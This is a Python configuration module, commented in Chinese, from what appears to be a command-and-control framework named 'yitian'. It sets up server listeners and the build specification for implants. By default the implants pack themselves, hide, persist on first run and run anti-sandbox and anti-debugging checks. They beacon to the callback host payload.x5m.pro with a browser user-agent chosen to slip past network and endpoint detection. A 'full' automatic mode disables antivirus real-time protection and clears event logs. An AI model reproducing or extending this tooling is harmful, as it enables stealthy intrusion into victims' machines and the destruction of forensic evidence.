"""配置模型：服务端设置、植入体构建规格、malleable 传输画像。"""

import json
import os
import secrets
from .endpoints import normalize_endpoints


def normalize_mesh(v):
    """F6 mesh 配置规范化；缺省 off 保持旧行为。"""
    d = v if isinstance(v, dict) else {}
    mode = str(d.get("mode") or "off").lower()
    if mode not in ("off", "auto", "relay_only"):
        mode = "off"
    cands = []
    for c in (d.get("parent_candidates") or [])[:16]:
        if not isinstance(c, dict):
            continue
        host = str(c.get("host") or "").strip()
        try:
            port = int(c.get("port") or 0)
        except (TypeError, ValueError):
            continue
        if host and 1 <= port <= 65535 and not any(x["host"] == host and x["port"] == port for x in cands):
            cands.append({"host": host, "port": port})
    disc = d.get("discovery") if isinstance(d.get("discovery"), dict) else {}
    try:
        mh = max(1, min(8, int(d.get("max_hops", 3))))
    except (TypeError, ValueError):
        mh = 3
    try:
        mc = max(1, min(64, int(d.get("max_children", 16))))
    except (TypeError, ValueError):
        mc = 16
    return {"mode": mode, "parent_candidates": cands,
            "discovery": {"enabled": bool(disc.get("enabled", False)),
                          "port": int(disc.get("port", 37020) or 37020),
                          "interval_s": float(disc.get("interval_s", 3) or 3),
                          "timeout_s": float(disc.get("timeout_s", 15) or 15)},
            "max_hops": mh, "max_children": mc, "advertise": bool(d.get("advertise", True)),
            "prefer_relay": bool(d.get("prefer_relay", False))}

DEFAULT_DIR = os.path.join(os.path.expanduser("~"), ".yitian")


class ConfigError(ValueError):
    """配置非法。服务端启动前校验失败时抛出，调用方应立即退出。"""


def _nearest_existing(path):
    """返回 path 或它最近的已存在祖先目录。用于启动期检查可写性。"""
    p = os.path.abspath(path)
    while p and not os.path.exists(p):
        parent = os.path.dirname(p)
        if parent == p:
            break
        p = parent
    return p


def validate_config(cfg):
    """启动期配置校验（fail-fast）。

    只在服务端启动入口调用，不修改 cfg。逐项检查端口范围、端口冲突、
    数值区间、token 强度、TLS 证书成对存在、数据目录可写。错误全部收集
    后一次抛 ConfigError，避免改一个报一个。
    """
    d = cfg.data if hasattr(cfg, "data") else (cfg or {})
    errs = []

    def is_int(v):
        return isinstance(v, int) and not isinstance(v, bool)

    name = d.get("server_name")
    if not isinstance(name, str) or not name.strip() or len(name) > 64:
        errs.append("server_name 必须是非空字符串（≤64 字符）")
    for k in ("bind_host", "api_host", "default_payload_host"):
        v = d.get(k)
        if not isinstance(v, str) or not v.strip():
            errs.append("%s 必须是非空字符串" % k)

    ports = {}
    for k, lo, hi in (("tcp_port", 1, 65535), ("http_port", 1, 65535),
                      ("https_port", 0, 65535), ("api_port", 1, 65535),
                      ("dns_port", 1, 65535)):
        v = d.get(k)
        if not is_int(v) or not (lo <= v <= hi):
            errs.append("%s 必须是 %d~%d 的整数（当前 %r）" % (k, lo, hi, v))
        else:
            ports[k] = v
    active = [(k, ports[k]) for k in ("tcp_port", "http_port", "api_port")
              if k in ports]
    if ports.get("https_port"):
        active.append(("https_port", ports["https_port"]))
    seen = {}
    for k, v in active:
        if v in seen:
            errs.append("%s 与 %s 端口冲突（%d）" % (k, seen[v], v))
        seen[v] = k

    for k, lo, hi in (("max_sessions", 1, 100000), ("default_sleep", 1, 86400),
                      ("default_jitter", 0, 90)):
        v = d.get(k)
        if not is_int(v) or not (lo <= v <= hi):
            errs.append("%s 必须是 %d~%d 的整数（当前 %r）" % (k, lo, hi, v))

    mb = d.get("max_body_mb", 32)
    if not is_int(mb) or not (1 <= mb <= 256):
        errs.append("max_body_mb 必须是 1~256 的整数（当前 %r）" % (mb,))
    co = d.get("cors_origins", "")
    co_list = [x.strip() for x in co.split(",") if x.strip()] if isinstance(co, str) else co
    if not isinstance(co_list, list) or any(
            not isinstance(x, str) or (x != "*" and not x.startswith(("http://", "https://")))
            for x in co_list):
        errs.append("cors_origins 必须是逗号分隔的 http(s):// Origin 列表或 \"*\"")

    token = d.get("api_token")
    if not isinstance(token, str) or len(token.strip()) < 16:
        errs.append("api_token 必须是不短于 16 字符的字符串（当前长度 %s）"
                    % (len(token) if isinstance(token, str) else "无效"))
    elif token != token.strip():
        errs.append("api_token 不能带首尾空白")

    for k in ("http_uri_poll", "http_uri_result"):
        v = d.get(k)
        if not isinstance(v, str) or not v.startswith("/"):
            errs.append("%s 必须是以 / 开头的路径" % k)

    cert, key = d.get("tls_cert") or "", d.get("tls_key") or ""
    if bool(cert) != bool(key):
        errs.append("tls_cert 与 tls_key 必须同时配置或同时留空")
    elif cert and key:
        for label, p in (("tls_cert", cert), ("tls_key", key)):
            if not isinstance(p, str) or not os.path.isfile(p):
                errs.append("%s 指向的文件不存在: %r" % (label, p))

    for k in ("db_path", "loot_dir"):
        v = d.get(k)
        if not isinstance(v, str) or not v.strip():
            errs.append("%s 必须是非空路径字符串" % k)
            continue
        base = _nearest_existing(os.path.dirname(os.path.abspath(v)))
        if not os.path.isdir(base) or not os.access(base, os.W_OK):
            errs.append("%s 的父目录不可写: %s" % (k, base))

    if errs:
        raise ConfigError("；".join(errs))
    return None


def _safe_payload_name(name):
    """把构建名清洗成可安全拼接的文件名。

    只保留字母数字与 . _ -，其余一律替换成 _；把连续的 `.` 折叠成单个
    （`....//x` 这种绕过写法会被压平），去掉首尾的点与下划线，
    限长 64。返回空串表示清洗后不可用。
    """
    s = str(name or "").strip()
    if not s:
        return ""
    out = []
    for ch in s:
        if ch.isalnum() or ch in "._-":
            out.append(ch)
        else:
            out.append("_")
    s = "".join(out)
    # 折叠连续的点：`....` -> `.`，`..` -> `.`。
    # 单靠 lstrip(".") 只能去掉开头的点，中间的 `a..b` 仍会留下 `..`，
    # 虽然拼成路径时不会穿越（分隔符已被换成 _），但名字里带 .. 本身
    # 就是可疑特征，且 Windows 会把它当非法名处理。
    while ".." in s:
        s = s.replace("..", ".")
    s = s.strip("._-")
    return s[:64]


class Config:
    def __init__(self, path=None):
        self.path = path or os.path.join(DEFAULT_DIR, "server.json")
        self.data = {
            "server_name": "yitian",
            "bind_host": "0.0.0.0",
            "tcp_port": 8443,
            "http_port": 8080,
            "https_port": 0,
            "dns_port": 53,
            "dns_domain": "cdn.example.com",
            "api_host": "127.0.0.1",
            "api_port": 5000,
            "api_token": secrets.token_urlsafe(32),
            "db_path": os.path.join(DEFAULT_DIR, "yitian.db"),
            "loot_dir": os.path.join(DEFAULT_DIR, "loot"),
            "tls_cert": "",
            "tls_key": "",
            "default_sleep": 5,
            "default_jitter": 20,
            "max_sessions": 512,
            # 管理面 API 单次请求体上限（MB）。默认 32；大文件请调大或走独立配额。
            "max_body_mb": 32,
            # CORS 白名单：空 = 仅同源；逗号分隔的 Origin 列表或 "*"（仅本地开发用）。
            "cors_origins": "",
            # 构建面板「回连地址」的默认值。用域名而不是 IP：
            # 服务端换机器、换线路、加 CDN 时只改 DNS，已经发出去的载荷
            # 不用重新生成。填 IP 的话换一次就得全部重做。
            # 想用 IP 直接在面板里改，这里只是初始值。
            "default_payload_host": "payload.x5m.pro",
            "http_uri_poll": "/api/v1/status",
            "http_uri_result": "/api/v1/metrics",
            "http_user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                               "(KHTML, like Gecko) Chrome/124.0 Safari/537.36",
        }

    def load(self):
        if os.path.exists(self.path):
            with open(self.path, "r", encoding="utf-8") as fh:
                self.data.update(json.load(fh))
        return self

    def save(self):
        os.makedirs(os.path.dirname(self.path) or ".", exist_ok=True)
        with open(self.path, "w", encoding="utf-8") as fh:
            json.dump(self.data, fh, indent=2, ensure_ascii=False)
        try:
            os.chmod(self.path, 0o600)
        except OSError:
            pass

    def __getattr__(self, item):
        try:
            return self.data[item]
        except KeyError:
            raise AttributeError(item)

    def get(self, key, default=None):
        return self.data.get(key, default)

    def set(self, key, value):
        """写入一个运行时配置项（不落盘）。

        以 `_` 开头的键是进程内状态（如 `_socks_target`），刻意不写进
        server.json，跳板目标会话是易失的，重启后应按「第一个存活会话」
        重新推断，把上次的 sid 持久化下来只会指向一个已死会话。
        """
        self.data[key] = value
        if not key.startswith("_"):
            self.save()
        return value


class BuildSpec:
    """植入体构建规格。生成器据此渲染单文件 payload。"""

    @staticmethod
    def _num(v, default, lo, hi):
        """把构建面板传来的任意值转成 [lo, hi] 内的整数。

        构建参数直接来自 JSON 表单，操作员手填端口 / sleep 时打错字
        （"1844a"、空串、null）会让裸 int() 抛 ValueError，一路冒到
        dispatch 变成 500，控制台只显示「构建失败」而看不出是哪个字段
        写错了。这里兜成默认值，并把越界值夹回合法区间
        端口 0 或 70000 生成的载荷根本连不上，sleep 0 会让 beacon
        变成死循环打爆 CPU。
        """
        try:
            n = int(v)
        except (TypeError, ValueError, OverflowError):
            return default
        return lo if n < lo else (hi if n > hi else n)

    def __init__(self, **kw):
        # name 会被四个 builder 直接拼进输出路径，必须在这里清洗：
        # 只留安全字符，去掉路径分隔符与 ..，限长 64。
        # 否则 `../../.ssh/authorized_keys` 这类 name 会把产物写出 payloads 目录。
        raw_name = kw.get("name") or ""
        self.name = _safe_payload_name(raw_name) or "yj_" + secrets.token_hex(4)
        # 回连地址允许填域名。原先默认 127.0.0.1，一旦前端漏传就生成一个
        # 只有本机能连的载荷，双击运行看着正常，永远不上线。
        self.host = (kw.get("host") or "").strip() or "payload.x5m.pro"
        self.port = self._num(kw.get("port", 8443), 8443, 1, 65535)
        self.transport = kw.get("transport", "tcp")      # tcp | http | https | dns
        self.mode = kw.get("mode", "session")            # session | beacon
        self.sleep = self._num(kw.get("sleep", 5), 5, 1, 86400)
        self.jitter = self._num(kw.get("jitter", 20), 20, 0, 90)
        self.server_pub = kw["server_pub"]               # bytes(32)
        self.build_id = kw.get("build_id") or secrets.token_bytes(16)
        self.build_token = kw.get("build_token") or secrets.token_bytes(32)
        self.uri_poll = kw.get("uri_poll", "/api/v1/status")
        self.uri_result = kw.get("uri_result", "/api/v1/metrics")
        # 默认 UA 必须是完整的浏览器标识。
        # 原先的默认值是裸 "Mozilla/5.0"，而真实浏览器从不只发这一段——
        # Chrome 会带 AppleWebKit/537.36 (KHTML, like Gecko) Chrome/xxx
        # Safari/537.36。一个只有 "Mozilla/5.0" 的 UA 在任何出口设备、
        # NDR、EDR 的 HTTP 日志里都是最显眼的一行：正常用户不产生它，
        # 而每个 C2 框架的默认模板都长这样。改成一个与当前主流 Chrome
        # 一致的完整串，混在真实流量里无法区分。
        self.user_agent = kw.get("user_agent") or (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/124.0 Safari/537.36")
        self.dns_domain = kw.get("dns_domain", "cdn.example.com")
        # DNS 传输的 resolver/resolver_port 是独立于 host/port 的字段；F2
        # 用它们合成默认 endpoint，必须在这里保存，不能只靠 builder 写 cfg，
        # 否则 endpoint 会以空 resolver/0 端口覆盖顶层值（DNS 会被打到 :53）。
        self.resolver = (kw.get("resolver") or "").strip()
        self.resolver_port = self._num(kw.get("resolver_port", 0), 0, 0, 65535)
        self.parent = kw.get("parent", "")               # P2P 父节点 ID
        self.mesh = normalize_mesh(kw.get("mesh"))
        self.rhythm = dict(kw.get("rhythm")) if isinstance(kw.get("rhythm"), dict) else {}
        if "sleep" in self.rhythm:
            self.sleep = max(1, min(86400, int(self.rhythm.get("sleep") or self.sleep)))
        if "jitter" in self.rhythm:
            self.jitter = max(0, min(90, int(self.rhythm.get("jitter") or 0)))
        self.kill_date = kw.get("kill_date", "")
        self.debug = bool(kw.get("debug", False))
        # ---- 加壳与驻留 ----
        # 默认全开：操作员不需要在构建面板上勾任何东西，
        # 生成的产物一落地就自己加壳、自己隐藏、自己写自启。
        self.pack = bool(kw.get("pack", True))            # 是否加壳
        self.exe = bool(kw.get("exe", False))             # 是否编译为单文件 exe
        self.sourceless = bool(kw.get("sourceless", True))  # 是否剥源码
        self.autopersist = bool(kw.get("autopersist", True))  # 首次运行自动持久化
        self.autohide = bool(kw.get("autohide", True))    # 首次运行自动迁移隐藏
        self.persist_method = kw.get("persist_method", "auto")
        self.icon = kw.get("icon", "")
        self.console = bool(kw.get("console", False))     # exe 是否带控制台窗口
        self.disguise = kw.get("disguise", "")            # exe 版本信息伪装画像
        self.strip = bool(kw.get("strip", False))         # 极限裁剪（去调试资源）
        self.lite = bool(kw.get("lite", False))           # 基础版：仅核心能力，后续扩展
        # ---- 对抗层 ----
        self.evasion = bool(kw.get("evasion", True))           # 启动期反沙箱/反调试门禁
        self.evasion_strict = bool(kw.get("evasion_strict", False))  # 命中后长休眠而非退出
        # ---- 全自动行动 ----
        # auto_ops: 上线后自动跑对抗 / 持久化叠加 / 痕迹清理 / 杀软对策。
        # auto_ops_level: safe 不做破坏连接的动作；full 额外关实时保护、清事件日志。
        self.auto_ops = bool(kw.get("auto_ops", True))
        self.auto_ops_level = kw.get("auto_ops_level", "full")
        self.endpoints = normalize_endpoints(kw.get("endpoints"), {
            "transport": self.transport, "mode": self.mode, "host": self.host,
            "port": self.port, "uri_poll": self.uri_poll, "user_agent": self.user_agent,
            "dns_domain": self.dns_domain, "resolver": getattr(self, "resolver", ""),
            "resolver_port": getattr(self, "resolver_port", 0)})

    def to_dict(self):
        d = dict(self.__dict__)
        d["server_pub"] = self.server_pub.hex()
        d["build_id"] = self.build_id.hex()
        d["build_token"] = self.build_token.hex()
        return d
